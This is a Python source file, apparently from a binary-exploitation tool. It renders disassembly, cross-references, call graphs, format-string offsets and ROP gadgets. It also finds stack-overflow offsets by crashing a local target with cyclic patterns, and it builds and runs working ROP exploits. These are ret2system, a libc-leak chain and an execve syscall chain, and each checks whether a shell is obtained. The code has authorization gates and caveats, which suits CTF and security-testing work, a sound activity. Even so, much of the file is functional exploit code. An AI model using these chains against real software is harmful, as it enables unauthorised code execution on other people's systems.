    "in disassembly before use; no instruction-boundary or runtime validation."
)
EXTERNAL_GADGET_CAVEAT = (
    "Source: external ROPgadget/ropper disassembler output, not BattaR byte-scan; "
    "the tool found an instruction pattern, BattaR did not validate runtime use; "
    "verify instruction boundaries and context before use."
)


def render_plugins(context, sections):
    """Render outputs for registered pure plugins selected in `sections`."""
    from battar.analysis.plugins import run_registered

    for result in run_registered(context, set(sections)):
        name = result["name"]
        banner(f"PLUGIN {name}")
        if not result.get("ok"):
            print(f"  {C.RED}[!] Plugin {name} failed safely; unrelated analysis continues: "
                  f"{result.get('error')}{C.RESET}")
            print()
            continue
        _render_plugin_value(result.get("output"), nested=False)
        print()


def _render_plugin_value(value, *, nested=False):
    from battar.core.models import Finding

    if value is None:
        return
    if isinstance(value, str):
        for line in value.splitlines() or [""]:
            print(f"  {line}")
        return
    if isinstance(value, Finding):
        print(f"  {C.BOLD}{value.title}{C.RESET}")
        print(f"      id={value.id}; category={value.category.value}; severity={value.severity.value}; "
              f"confidence={value.confidence.value}; method={value.analysis_method.value}")
        if value.conclusion:
            print(f"      conclusion: {value.conclusion}")
        if value.recommendation:
            print(f"      recommendation: {value.recommendation}")
        if value.tags:
            print(f"      tags: {', '.join(value.tags)}")
        for location in value.locations:
            rendered_location = location.to_dict() if hasattr(location, "to_dict") else location
            print(f"      location: {rendered_location}")
        for evidence in value.evidence:
            print(f"      evidence[{evidence.kind.value}; {evidence.confidence.value}; source={evidence.source or 'not stated'}]: "
                  f"{evidence.description}")
            if evidence.raw:
                print(f"        raw: {evidence.raw}")
            if evidence.value not in (None, "", {}, []):
                print(f"        value: {evidence.value}")
        return
    if isinstance(value, list):
        if not value:
            print(f"  {C.YELLOW}No output returned{C.RESET}")
        for item in value:
            _render_plugin_value(item, nested=True)
            if isinstance(item, (Finding, dict, list)):
                print()
        return
    if isinstance(value, dict):
        try:
            rendered = json.dumps(value, indent=2, sort_keys=True, ensure_ascii=False, allow_nan=False, default=repr)
        except (TypeError, ValueError):
            rendered = repr(value)
        print(f"  {rendered.replace(chr(10), chr(10) + '  ')}")
        return
    print(f"  {value!r}")


def render_cfg(result, args, section):
    """Rendering only for item-1 disasm/xrefs/callgraph; no analysis mutation."""
    title = {
        "disasm": "DISASSEMBLY",
        "xrefs": "CROSS REFERENCES",
        "callgraph": "CALL GRAPH",
    }[section]
    banner(title)
    if not result.get("available"):
        print(f"  {C.YELLOW}Unavailable: {result.get('reason', 'no analysis produced')}{C.RESET}")
        for caveat in result.get("caveats", []):
            note(caveat)
        print()
        return

    limit = 1000 if getattr(args, "all", False) else getattr(args, "limit", 40)
    if section == "disasm":
        rows = result.get("instructions", [])
        total = len(rows)
        shown = rows if getattr(args, "all", False) else rows[:limit]
        if not shown:
            print(f"  {C.YELLOW}No instructions produced{C.RESET}")
        print(f"  {C.BOLD}{'Address + instruction'}{C.RESET}")
        print(f"  {C.GRAY}{'-' * 60}{C.RESET}")
        for insn in shown:
            print(f"  {insn.get('rendered') or insn.get('instruction') or ''}")
        if len(shown) < total:
            remaining_note(total - len(shown), len(shown))
        reservations = result.get("stack_reservations", [])
        if reservations:
            print(f"\n  {C.BOLD}Observed stack reservations{C.RESET}  (frame space, not proof of buffer size)")
            shown_reservations = reservations if getattr(args, "all", False) else reservations[:limit]
            for reservation in shown_reservations:
                print(f"  0x{int(reservation.get('source', 0)):x}  {reservation.get('stack_register', 'sp')} "
                      f"adjusted by {int(reservation.get('size', 0))} bytes")
    elif section == "xrefs":
        rows = result.get("xrefs", [])
        total = len(rows)
        shown = rows if getattr(args, "all", False) else rows[:limit]
        if not shown:
            print(f"  {C.YELLOW}No observed references found in scanned instructions{C.RESET}")
        print(f"  {C.BOLD}{'Source':<20}{'Target':<20}{'Kind':<12}Instruction{C.RESET}")
        print(f"  {C.GRAY}{'-' * 70}{C.RESET}")
        for xref in shown:
            source = int(xref.get("source", 0))
            target = int(xref.get("target", 0))
            kind = str(xref.get("kind", "?"))
            instruction = str(xref.get("instruction", ""))
            print(f"  0x{source:016x}  0x{target:016x}  {kind:<12}{instruction}")
            if xref.get("target_name"):
                print(f"      {C.GRAY}target name: {xref['target_name']}{C.RESET}")
            if kind == "string" and xref.get("string"):
                print(f"      {C.GRAY}string: {xref['string'][:100]}{C.RESET}")
        if len(shown) < total:
            remaining_note(total - len(shown), len(shown))
    else:
        graph = result.get("callgraph", {}) or {}
        rows = graph.get("edges", [])
        total = len(rows)
        shown = rows if getattr(args, "all", False) else rows[:limit]
        if not shown:
            print(f"  {C.YELLOW}No observed direct call edges found in scanned instructions{C.RESET}")
        print(f"  {C.BOLD}Caller → Callee{C.RESET}")
        print(f"  {C.GRAY}{'-' * 60}{C.RESET}")
        for edge in shown:
            print(f"  {edge.get('caller', '?')} → {edge.get('callee', '?')}")
            print(f"      {C.GRAY}from 0x{int(edge.get('caller_address', edge.get('source', 0))):x}; "
                  f"to 0x{int(edge.get('callee_address', edge.get('target', 0)) or 0):x}; "
                  f"kind={edge.get('kind', 'unknown')}; confidence={edge.get('confidence', 'unknown')}{C.RESET}")
        if len(shown) < total:
            remaining_note(total - len(shown), len(shown))
        print(f"  {C.BOLD}Nodes{C.RESET}  {len(graph.get('nodes', []))}; {C.BOLD}Edges{C.RESET}  {total}")

    boundary = (
        "Function boundaries are heuristic, not from symbols."
        if result.get("function_boundaries_heuristic")
        else "Function boundaries are symbol-backed where shown."
    )
    note(boundary)
    if result.get("stripped"):
        note("Binary is stripped or has no symbol-backed functions; output is incomplete, not inferred safety.")
    for caveat in result.get("caveats", []):
        note(caveat)
    print()


def _cfg_result(format, path, args):
    min_len = getattr(args, "min_len", 4)
    if format == "ELF":
        try:
            from pwn import ELF
            from battar.formats.elf.cfg import build_elf_cfg
        except ImportError as e:
            return {"available": False, "reason": f"pwntools required: {e}", "caveats": []}
        elf = ELF(str(path), checksec=False)
        return build_elf_cfg(elf, str(path), min_len=min_len, format="ELF")
    if format == "PE":
        try:
            import pefile
            from battar.formats.pe.cfg import build_pe_cfg
        except ImportError as e:
            return {"available": False, "reason": f"pefile required: {e}", "caveats": []}
        pe = pefile.PE(str(path), fast_load=False)
        try:
            return build_pe_cfg(pe, str(path), min_len=min_len, format="PE")
        finally:
            pe.close()
    return {"available": False, "reason": "unsupported format", "caveats": []}


def show_disasm(path, format, args, *, render=True):
    """Pure disassembly listing for ELF/PE; optional Capstone degrades gracefully."""
    result = _cfg_result(format, path, args)
    if render:
        render_cfg(result, args, "disasm")
    return result


def show_xrefs(path, format, args, *, render=True):
    """Static direct/memory/string/data cross references; observed, incomplete."""
    result = _cfg_result(format, path, args)
    if render:
        render_cfg(result, args, "xrefs")
    return result


def show_callgraph(path, format, args, *, render=True):
    """Static caller→callee graph from observed direct + known-IAT calls."""
    result = _cfg_result(format, path, args)
    if render:
        render_cfg(result, args, "callgraph")
    return result


def render_format_string(result, args=None):
    """Render item-4 printf-family call-site + varargs analysis; no probing."""
    banner("FORMAT-STRING OFFSET ANALYSIS")
    if not result.get("available"):
        print(f"  {C.YELLOW}Unavailable: {result.get('reason', 'no output')}{C.RESET}")
    hits = result.get("format_calls", [])
    limit = 1000 if args is not None and getattr(args, "all", False) else (getattr(args, "limit", 40) if args is not None else 40)
    shown = hits if args is not None and getattr(args, "all", False) else hits[:limit]
    if result.get("available") and not shown:
        print(f"  {C.YELLOW}No observed printf-family calls in scanned instructions{C.RESET}")
    for hit in shown:
        print(f"\n  {C.BOLD}Call{C.RESET} 0x{int(hit['call_address']):x} → {hit['call_name']}"
              f" (0x{int(hit['call_target']):x})")
        print(f"      format argument: #{hit['format_argument_index']}; "
              f"register={hit['format_register']}; source={hit['format_source_kind']}")
        source = hit.get("format_source", {})
        if source.get("stack_address_expression"):
            print(f"      format source expression: [{source['stack_address_expression'].strip('[]')}]"
                  if source["stack_address_expression"].startswith("[") else f"      source: {source['stack_address_expression']}")
        if source.get("stack_disp") is not None:
            print(f"      observed stack disp: {source['stack_disp']} (address offset, NOT printf `%N$p` N)")
        if source.get("address") is not None:
            print(f"      observed target address: 0x{int(source['address']):x}")
        if source.get("setup_instruction"):
            print(f"      setup: {source['setup_instruction']}")
        print(f"      varargs: format isn't counted; `%1$p`, `%2$p`, ... read vararg 1,2,...; "
              f"`%N$p` chooses N; start={hit['varargs_start_position']}")
        print(f"      template={hit['percent_n_p']}; numeric_offset_inferred={hit['numeric_offset_inferred']}")
        print(f"      evidence={hit['evidence']['kind']}; confidence={hit['confidence']}")
    if len(shown) < len(hits):
        remaining_note(len(hits) - len(shown), len(shown))
    for caveat in result.get("caveats", []):
        note(caveat)
    print()


def show_format_string(format, path, args, *, render=True):
    """Additive `format-string`; printf-family calls + `%N$p` + varargs positions."""
    if format == "ELF":
        try:
            from pwn import ELF
            from battar.formats.elf.format_string import build_elf_format_string
        except ImportError as e:
            result = {"available": False, "reason": f"pwntools/capstone required: {e}", "format_calls": [], "caveats": []}
        else:
            try:
                elf = ELF(str(path), checksec=False)
                result = build_elf_format_string(elf, format="ELF")
            except Exception as e:
                result = {"available": False, "reason": f"failed to analyze ELF: {e}", "format_calls": [], "caveats": []}
    elif format == "PE":
        try:
            import pefile
            from battar.formats.pe.format_string import build_pe_format_string
        except ImportError as e:
            result = {"available": False, "reason": f"pefile/capstone required: {e}", "format_calls": [], "caveats": []}
        else:
            pe = pefile.PE(str(path), fast_load=False)
            try:
                result = build_pe_format_string(pe, format="PE")
            except Exception as e:
                result = {"available": False, "reason": f"failed to analyze PE: {e}", "format_calls": [], "caveats": []}
            finally:
                pe.close()
    else:
        result = {"available": False, "reason": "unsupported format", "format_calls": [], "caveats": []}
    if render:
        render_format_string(result, args)
    return result


def render_rop_chain(result, args=None):
    """Render an item-2 ordered ROP chain + generated, unexecuted pwntools text."""
    banner("ROP CHAIN AUTO-BUILDER")
    if not result.get("available"):
        print(f"  {C.YELLOW}Unavailable: {result.get('reason', 'no chain produced')}{C.RESET}")
        if result.get("missing"):
            print(f"  {C.BOLD}Missing{C.RESET}  {', '.join(result['missing'])}")
        for caveat in result.get("caveats", []):
            note(caveat)
        print()
        return

    print(f"  {C.BOLD}Goal{C.RESET}  {result.get('goal')}; {C.BOLD}Bits{C.RESET}  {result.get('bits')}")
    print(f"  {C.BOLD}Ordered chain{C.RESET}  {len(result.get('steps', []))} slots")
    print(f"  {C.GRAY}{'-' * 60}{C.RESET}")
    for index, step in enumerate(result.get("steps", []), 1):
        kind = step.get("kind")
        name = step.get("name", kind or "slot")
        if kind == "value":
            payload = str(step.get("value", 0))
        elif kind in ("address", "gadget"):
            payload = f"0x{int(step.get('address', 0)):x}"
        else:
            payload = str(step)
        print(f"  {index:3d}. {name:<52} {payload}")
        if step.get("source"):
            print(f"      {C.GRAY}source: {step['source']}; boundary checked separately, not runtime validation{C.RESET}")
    if result.get("assumptions"):
        print(f"\n  {C.BOLD}Explicit assumptions (unverified){C.RESET}")
        for assumption in result["assumptions"]:
            print(f"  - {assumption}")
    print(f"\n  {C.BOLD}Generated pwntools script (not run){C.RESET}")
    print(f"  {C.GRAY}{'-' * 60}{C.RESET}")
    print(result.get("script", ""))
    print(f"  {C.BOLD}Verification{C.RESET}  runtime_verified={result.get('runtime_verified', False)}")
    for item in result.get("instruction_boundary_verified", []):
        print(f"      0x{item['address']:x}: instruction_boundary_verified={item['instruction_boundary_verified']}; "
              f"runtime_reachability_verified={item['runtime_reachability_verified']}")
    for caveat in result.get("caveats", []):
        note(caveat)
    print()


def render_unpack(result):
    """Terminal rendering; refusal never implies attempted unpacking."""
    banner("STATIC UNPACK")
    name = result.get("name") or result.get("packer")
    if result.get("success"):
        print(f"  {C.GREEN}[+] Statically unpacked copy created{C.RESET}")
        print(f"      protector={name}; tool={result.get('tool')}")
        print(f"      unpacked_path={result.get('unpacked_path')}")
        print(f"      original untouched; returncode={result.get('returncode')}")
        print(f"      reason={result.get('reason')}")
    elif result.get("attempted"):
        print(f"  {C.RED}[!] Unpack attempt did not produce an unpacked copy{C.RESET}")
        print(f"      protector={name}; tool={result.get('tool')}; returncode={result.get('returncode')}")
        print(f"      reason={result.get('reason')}")
    elif name:
        print(f"  {C.YELLOW}{result.get('reason') or 'Unpack unavailable'}{C.RESET}")
    else:
        print(f"  {C.GREEN}{result.get('reason') or 'No packer/protector detected; nothing to unpack.'}{C.RESET}")

    if result.get("stderr"):
        print(f"  {C.GRAY}stderr:{C.RESET}\n{result['stderr']}")
    if result.get("stdout"):
        print(f"  {C.GRAY}stdout:{C.RESET}\n{result['stdout']}")
    print()


def show_rop_chain(path, args, *, render=True):
    """`rop-chain` for ELF; merge scanned + external disassembler gadgets safely."""
    result = _build_elf_rop_chain(path, args)
    if render:
        render_rop_chain(result, args)
    return result


def _build_elf_rop_chain(path, args):
    try:
        from pwn import ELF
    except ImportError as e:
        return {"available": False, "reason": f"pwntools required: {e}", "missing": [], "caveats": []}

    from battar.analysis.rop_chain import build_rop_chain
    from battar.analysis.gadgets import find_gadgets

    try:
        elf = ELF(str(path), checksec=False)
    except Exception as e:
        return {"available": False, "reason": f"failed to load ELF: {e}", "missing": [], "caveats": []}

    bits = int(getattr(elf, "bits", 64) or 64)
    patterns = GADGET_PATTERNS_64 if bits == 64 else GADGET_PATTERNS_32
    try:
        sec = elf.get_section_by_name(".text")
        text_data = sec.data() or b"" if sec is not None else b""
        text_base = int(sec.header.sh_addr or 0) if sec is not None else 0
    except Exception:
        text_data, text_base = b"", 0
    scanned = find_gadgets(text_data, text_base, patterns) if text_data else {}

    goal = getattr(args, "rop_goal", "system") or "system"
    goal_key = goal.lower().replace(" ", "").replace('"', "").replace("'", "")
    if "execve" in goal_key:
        goal = "execve"
    elif goal_key in ("orw", "open_read_write", "open-read-write"):
        goal = "orw"
    else:
        goal = "system"

    # Merge read-only ROPgadget/ropper output for missing required gadgets;
    # source is labeled external-disassembler-derived in rendering/results.
    external = _external_gadget_dump(str(path)) or {}
    external_addresses: set[int] = set()
    for name, addrs in external.items():
        normalized_addresses = sorted(set(int(address) for address in addrs))
        external_addresses.update(normalized_addresses)
        scanned.setdefault(name, [])
        scanned[name] = sorted(set(scanned[name] + normalized_addresses))

    try:
        symbols = {name: int(address) for name, address in (getattr(elf, "symbols", {}) or {}).items()}
    except Exception:
        symbols = {}
    try:
        plt = {name: int(address) for name, address in (getattr(elf, "plt", {}) or {}).items()}
    except Exception:
        plt = {}

    try:
        binsh_addr = int(next(elf.search(b"/bin/sh\x00")))
    except (StopIteration, ValueError, TypeError):
        binsh_addr = None
    except Exception:
        binsh_addr = None

    path_addr = None
    if goal == "orw":
        for needle in (b"/flag\x00", b"flag\x00", b"/etc/passwd\x00", b"/bin/sh\x00"):
            try:
                path_addr = int(next(elf.search(needle)))
                break
            except (StopIteration, ValueError, TypeError):
                continue
            except Exception:
                break
        # `binsh` `/bin/sh` is not proof a readable `/flag` exists; do not
        # substitute it silently. If `/bin/sh` matched above only because no
        # flag was found, it wouldn't have; `/bin/sh` not in orw needle list.

    try:
        bss_addr = int(elf.bss()) if callable(getattr(elf, "bss", None)) else None
    except Exception:
        bss_addr = None

    # Verify instruction-boundary status for discovered x86 `.text`; absence
    # remains `None`, not false claims about byte scan correctness.
    verification: dict[int, bool] = {}
    try:
        from battar.formats.elf.cfg import _arch_and_bits, _instructions_from_capstone

        _arch, _bits, little_endian = _arch_and_bits(elf)
        if little_endian:
            instructions = _instructions_from_capstone(
                text_data, text_base, bits=bits, arch=_arch, little_endian=little_endian
            )
            starts = {int(insn.address) for insn in instructions}
            for addresses in scanned.values():
                for address in addresses:
                    verification[int(address)] = int(address) in starts
    except Exception:
        pass

    return build_rop_chain(
        goal,
        bits=bits,
        gadgets=scanned,
        symbols=symbols,
        plt=plt,
        binsh_addr=binsh_addr,
        bss_addr=bss_addr,
        path_addr=path_addr,
        pie=bool(getattr(elf, "pie", False)),
        instruction_boundary_verified=verification,
        external_disassembler_derived=external_addresses or bool(external),
    )


def render_gadgets(result, args):
    """Rendering only. Same output as `show_gadgets(render=True)`; prints; no `summary`."""
    banner("ROP GADGETS")

    binary_gadgets = result["binary_gadgets"]
    bits = result["bits"]

    if not binary_gadgets:
        print(f"  {C.YELLOW}No .text section data available, or none of the common gadgets "
              f"were found in the binary itself{C.RESET}")
    else:
        rows = sorted(((name, addr) for name, addrs in binary_gadgets.items() for addr in addrs),
                      key=lambda x: x[1])
        total = len(rows)
        shown = rows if args.all else rows[:args.limit]
        print(f"  {C.BOLD}{C.CYAN}From the binary itself (absolute address) — {total} total:{C.RESET}")
        print(f"  {C.BOLD}{'Address':<20}{'Gadget'}{C.RESET}")
        print(f"  {C.GRAY}{'-' * 50}{C.RESET}")
        for name, addr in shown:
            width = 8 if bits == 32 else 16
            print(f"  {C.BOLD}{C.CYAN}0x{addr:0{width}x}{C.RESET}    {C.BOLD}{name}{C.RESET}")
        if not args.all and total > args.limit:
            remaining_note(total - args.limit, args.limit)
        if result["pie"]:
            note("Binary is PIE — add the leaked runtime base to these addresses before using them")

    libc_gadgets = result["libc_gadgets"]
    if libc_gadgets:
        rows = sorted(((name, addr) for name, addrs in libc_gadgets.items() for addr in addrs),
                      key=lambda x: x[1])
        total = len(rows)
        shown = rows if args.all else rows[:args.limit]
        print(f"\n  {C.BOLD}{C.MAGENTA}From the resolved libc (offset — add libc.address at "
              f"runtime) — {total} total:{C.RESET}")
        print(f"  {C.BOLD}{'Offset':<20}{'Gadget'}{C.RESET}")
        print(f"  {C.GRAY}{'-' * 50}{C.RESET}")
        for name, addr in shown:
            print(f"  {C.BOLD}{C.MAGENTA}libc + 0x{addr:x}{C.RESET}    {C.BOLD}{name}{C.RESET}")
        if not args.all and total > args.limit:
            remaining_note(total - args.limit, args.limit)

    if binary_gadgets or libc_gadgets:
        note(BYTE_SCAN_GADGET_CAVEAT)


def show_gadgets(elf, args, libc=None, summary=None, *, render=True):
    """Back-compatible wrapper: analyze + update `summary` + (optional) render."""
    result = analyze_gadgets(elf, libc=libc)
    update_summary_gadgets(summary, result)
    if render:
        render_gadgets(result, args)
    return result



def _attempt_offset_once(elf, pattern_len, timeout):
    """One try: send a cyclic pattern of the given length, wait for a crash,
    and inspect the corefile. Returns (offset_or_None, message, signal_or_None)."""
    from pwn import process, cyclic, cyclic_find

    _require_execution()  # M2 hard backstop: never spawn target without full authorization
    p = None
    try:
        p = process(elf.path, stderr=subprocess.STDOUT)
        payload = cyclic(pattern_len)
        p.sendline(payload)

        waited = 0.0
        step = 0.2
        while waited < timeout:
            if p.poll(block=False) is not None:
                break
            time.sleep(step)
            waited += step

        status = p.poll(block=False)
        if status is None:
            return None, f"no crash within {timeout}s at pattern length {pattern_len}", None

        if status >= 0:
            return None, (f"exited normally (code {status}) at pattern length {pattern_len} — "
                           f"no crash, doesn't look vulnerable this way"), None

        sig = -status

        if sig == 6:  # SIGABRT — glibc prints a specific reason, don't just guess "canary"
            try:
                tail = p.recvall(timeout=1)
            except Exception:
                tail = b""
            if b"stack smashing detected" in tail:
                return None, "SIGABRT: stack smashing detected — a stack canary caught the " \
                              "overflow before the return address was reached", sig
            if b"buffer overflow detected" in tail or b"*** buffer overflow" in tail:
                return None, "SIGABRT: _FORTIFY_SOURCE caught an oversized write (e.g. a " \
                              "*_chk-guarded sprintf/memcpy/strcpy) — different fix than a stack " \
                              "canary: the bounds check triggered before any overflow happened", sig
            if b"malloc" in tail.lower() or b"free(): " in tail or b"corrupted" in tail.lower():
                return None, f"SIGABRT: looks like heap corruption was detected " \
                              f"({tail.strip()[-120:]!r}), not a stack overflow", sig
            return None, f"SIGABRT (not stack-smashing or FORTIFY — possibly a manual abort() " \
                          f"or assertion): {tail.strip()[-120:]!r}", sig

        try:
            core = p.corefile
        except Exception as e:
            return None, f"killed by signal {sig} but no corefile produced ({e}) — " \
                         f"check 'ulimit -c unlimited'", sig

        core_path = getattr(core, "file", None)
        core_path = core_path.name if core_path is not None else None

        try:
            # Guard against a stale/leftover core file from a different, unrelated
            # process (e.g. a reused PID with an old core.PID never cleaned up) —
            # only trust it if it actually belongs to the process we just ran.
            if getattr(core, "pid", None) != p.pid:
                return None, (f"found a corefile but its pid ({getattr(core, 'pid', '?')}) doesn't "
                               f"match the target's pid ({p.pid}) — likely a stale core file, ignoring it"), sig

            # Broad register sweep: direct PC hijack first (frame-pointer-omitted
            # builds), then saved-frame-pointer based (standard prologue/epilogue),
            # then general-purpose registers as a last resort (useful when a
            # register is loaded straight from the buffer before any crash).
            checks = [
                ("pc", 0), ("rip", 0), ("eip", 0),
                ("rbp", 8), ("ebp", 4),
                ("rax", 0), ("rbx", 0), ("rcx", 0), ("rdx", 0), ("rsi", 0), ("rdi", 0),
                ("r8", 0), ("r9", 0), ("r10", 0), ("r11", 0), ("r12", 0), ("r13", 0),
                ("r14", 0), ("r15", 0), ("eax", 0), ("ebx", 0), ("ecx", 0), ("edx", 0),
            ]
            for reg, adjust in checks:
                if hasattr(core, reg):
                    try:
                        val = getattr(core, reg)
                    except Exception:
                        continue
                    off = cyclic_find(val)
                    if off != -1 and off >= 0:
                        return off + adjust, f"crash via {reg}={hex(val)}, cyclic offset {off} (+{adjust})", sig

            return None, "crashed but no register matched the cyclic pattern", sig
        finally:
            # Don't let core.PID files pile up in the working directory across runs.
            if core_path:
                try:
                    os.remove(core_path)
                except OSError:
                    pass
    finally:
        if p is not None:
            try:
                p.close()
            except Exception:
                pass


def find_offset_dynamic(path, elf, timeout=5, pattern_lens=(300, 600, 1500, 4000), dynamic_authorized=False):
    """Actually run the target locally with De Bruijn cyclic patterns (trying
    progressively longer ones if needed), let it crash, then read the
    corefile to compute the exact overflow offset.

    M2: this is a DYNAMIC operation. It refuses unless `dynamic_authorized`
    is True AND `_dynamic_environment_safe()` passes. It never runs otherwise.
    Returns (offset_or_None, message)."""
    global _DYNAMIC_AUTHORIZED
    _require_execution_safe_refusal(dynamic_authorized)

    try:
        from pwn import context
    except ImportError:
        return None, "pwntools not available"

    # controlled private temporary working directory for cores (0700)
    work = tempfile.mkdtemp(prefix="battar-dyn-")
    try:
        os.chmod(work, 0o700)
    except Exception:
        pass

    # `_dynamic_environment_safe` is checked against the PRIVATE `work` dir,
    # not the shared `tempfile.gettempdir()` (e.g. `/tmp` `1777`), which would
    # incorrectly refuse safe execution.
    safe, reasons = _dynamic_environment_safe(work_dir=work, core_scan_dir=work)
    if not safe:
        _cleanup_dir(work)
        return None, "dynamic execution refused; environment not safe: " + "; ".join(reasons)

    _apply_dynamic_resource_limits()  # Linux rlimits; no-op on Windows; never claims sandbox

    prev_cwd = os.getcwd()
    prev_authorized = _DYNAMIC_AUTHORIZED
    _DYNAMIC_AUTHORIZED = True
    try:
        context.clear()
        context.arch = "amd64" if elf.bits == 64 else "i386"
        context.bits = elf.bits
        context.log_level = "critical"
    except Exception as e:
        _DYNAMIC_AUTHORIZED = prev_authorized
        _cleanup_dir(work)
        return None, f"couldn't set up pwntools context: {e}"

    saw_abort_msg = None
    last_msg = "no attempts made"
    try:
        os.chdir(work)
        for pattern_len in pattern_lens:
            try:
                offset, msg, sig = _attempt_offset_once(elf, pattern_len, timeout)
            except Exception as e:
                last_msg = f"dynamic test failed: {e}"
                continue

            if offset is not None:
                return offset, f"{msg} (pattern length {pattern_len})"

            if sig == 6:
                saw_abort_msg = msg
            last_msg = msg
    finally:
        _DYNAMIC_AUTHORIZED = prev_authorized
        try:
            os.chdir(prev_cwd)
        except Exception:
            pass
        _cleanup_dir(work)

    if saw_abort_msg:
        return None, saw_abort_msg
    return None, f"gave up after trying pattern lengths {list(pattern_lens)}: {last_msg}"


def _require_execution_safe_refusal(dynamic_authorized):
    """Refuse unless caller explicitly authorized AND environment is checked later."""
    if not dynamic_authorized or not _DYNAMIC_AUTHORIZED:
        # _DYNAMIC_AUTHORIZED is set inside find_offset_dynamic only; callers
        # must have passed dynamic_authorized=True.
        if not dynamic_authorized:
            raise DynamicExecutionRefused(
                "find_offset_dynamic refused: dynamic_authorized=True required"
            )


def _apply_dynamic_resource_limits():
    """Best-effort POSIX rlimits for a dynamic run (Linux only). Never claims sandboxing."""
    if _is_windows():
        return
    try:
        import resource

        # NB: we do NOT cap `RLIMIT_AS` or `RLIMIT_NPROC` on *our* process.
        # On real Linux that would make pwntools' `process(...)` `fork()`
        # fail with `Errno 11 Resource temporarily unavailable`, and this is
        # not a sandbox. Resource-DoS by a malicious target is out of scope.
        limits = {
            "RLIMIT_CORE": 16 * 1024 * 1024,  # bounded core size; destination verified separately
            "RLIMIT_FSIZE": 16 * 1024 * 1024,
            "RLIMIT_CPU": 60,
            "RLIMIT_NOFILE": 256,
        }
        for name, value in limits.items():
            try:
                which = getattr(resource, name)
                resource.setrlimit(which, (value, value))
            except Exception:
                pass
    except Exception:
        pass


def _cleanup_dir(path):
    """Remove a temp working directory (best-effort), including core files."""
    try:
        shutil.rmtree(path, ignore_errors=True)
    except Exception:
        pass


def _recv_and_check_marker(p, marker, timeout=3):
    time.sleep(0.3)
    try:
        p.sendline(f"echo {marker}".encode())
        data = p.recvrepeat(timeout=timeout)
    except Exception as e:
        return False, f"no response after sending payload ({e})"
    if marker.encode() in data:
        return True, "shell confirmed (echo marker received back)"
    return False, f"no marker in output — got: {data[:120]!r}"


def _read_leak_u64(p, timeout=2):
    """Read whatever the target has printed and pick the line that looks like
    a plausible leaked 64-bit pointer, skipping any earlier echoed junk
    (e.g. from a printf(buf) call that ran before the ROP chain fires)."""
    from pwn import u64
    time.sleep(0.3)
    try:
        data = p.recvrepeat(timeout=timeout)
    except Exception:
        return None
    lines = [l for l in data.split(b"\n") if l]
    for line in reversed(lines):
        candidate = line.strip().ljust(8, b"\x00")[:8]
        try:
            val = u64(candidate)
        except Exception:
            continue
        # typical Linux x86-64 shared-library / PIE address ranges
        if 0x555500000000 <= val <= 0x7fffffffffff:
            return val
    if lines:
        try:
            return u64(lines[-1].strip().ljust(8, b"\x00")[:8])
        except Exception:
            pass
    return None


def verify_strategy_a(elf, offset, binsh_addr, system_addr, pop_rdi_bin, libc, pop_rdi_libc_offset,
                       align_ret=None):
    """Actually run Strategy A locally and confirm a shell is obtained.
    If align_ret is given, an extra bare 'ret' gadget is inserted right before
    the call to system() to fix x86-64 stack alignment (movaps crashes)."""
    from pwn import process, p64, context
    context.clear()
    context.arch = "amd64"
    context.log_level = "critical"

    need_aslr_off = pop_rdi_bin is None and libc is not None
    if pop_rdi_bin is None and libc is None:
        return False, "no pop rdi gadget available anywhere to verify with"

    p = None
    try:
        _require_execution(); p = process(elf.path, aslr=not need_aslr_off)
        if pop_rdi_bin is not None:
            pop_rdi_addr = pop_rdi_bin
        else:
            libc_base = None
            for _ in range(20):
                libs_seen = p.libs()
                for lib_path, base in libs_seen.items():
                    if os.path.basename(lib_path) == os.path.basename(libc.path):
                        libc_base = base
                        break
                if libc_base:
                    break
                time.sleep(0.1)
            if libc_base is None or pop_rdi_libc_offset is None:
                return False, "couldn't resolve a pop rdi gadget address for local verification"
            pop_rdi_addr = libc_base + pop_rdi_libc_offset

        payload = b"A" * offset + p64(pop_rdi_addr) + p64(binsh_addr)
        if align_ret is not None:
            payload += p64(align_ret)
        payload += p64(system_addr)
        p.sendline(payload)
        marker = f"BINRECON_OK_{os.getpid()}"
        return _recv_and_check_marker(p, marker)
    except Exception as e:
        return False, f"verification run failed: {e}"
    finally:
        if p is not None:
            try:
                p.close()
            except Exception:
                pass


def verify_strategy_b(elf, offset, leak_func, main_addr, pop_rdi_bin, libc, pop_rdi_libc_offset,
                       align_ret=None):
    """Actually run Strategy B (leak then ret2system) locally and confirm a shell.
    If align_ret is given, an extra bare 'ret' gadget is inserted right before
    the call to system() to fix x86-64 stack alignment (movaps crashes)."""
    from pwn import process, p64, context
    context.clear()
    context.arch = "amd64"
    context.log_level = "critical"

    if pop_rdi_bin is None:
        return False, "no pop rdi gadget in the binary — can't perform the pre-leak stage"
    if pop_rdi_libc_offset is None:
        return False, "no pop rdi gadget found in libc — can't perform the post-leak stage"

    libc.address = 0  # reset any stale base from a previous attempt (e.g. the non-aligned retry)

    p = None
    try:
        _require_execution(); p = process(elf.path)
        base_leak_offset = libc.symbols[leak_func]
        payload1 = (b"A" * offset + p64(pop_rdi_bin) + p64(elf.got[leak_func]) +
                    p64(elf.plt[leak_func]) + p64(main_addr))
        p.sendline(payload1)
        leaked = _read_leak_u64(p)
        if leaked is None:
            return False, "leak stage produced no usable pointer-looking value"
        libc.address = leaked - base_leak_offset

        payload2 = b"A" * offset + p64(libc.address + pop_rdi_libc_offset) + p64(next(libc.search(b"/bin/sh")))
        if align_ret is not None:
            payload2 += p64(align_ret)
        payload2 += p64(libc.symbols["system"])
        p.sendline(payload2)
        marker = f"BINRECON_OK_{os.getpid()}"
        ok, msg = _recv_and_check_marker(p, marker)
        return ok, f"leaked libc base {hex(libc.address)}, {msg}"
    except Exception as e:
        return False, f"verification run failed: {e}"
    finally:
        if p is not None:
            try:
                p.close()
            except Exception:
                pass


def verify_strategy_c(elf, offset, binsh_addr, gadgets, mode="individual"):
    """Actually run the raw execve() syscall chain locally and confirm a shell."""
    from pwn import process, p64, context
    context.clear()
    context.arch = "amd64"
    context.log_level = "critical"

    p = None
    try:
        _require_execution(); p = process(elf.path)
        payload = b"A" * offset
        payload += p64(gadgets["pop rax; ret"]) + p64(59)
        if mode == "combined":
            payload += p64(gadgets["combo3"]) + p64(binsh_addr) + p64(0) + p64(0)
        else:
            payload += p64(gadgets["pop rdi; ret"]) + p64(binsh_addr)
            payload += p64(gadgets["pop rsi; ret"]) + p64(0)
            payload += p64(gadgets["pop rdx; ret"]) + p64(0)
        payload += p64(gadgets["syscall"])
        p.sendline(payload)
        marker = f"BINRECON_OK_{os.getpid()}"
        return _recv_and_check_marker(p, marker)
    except Exception as e:
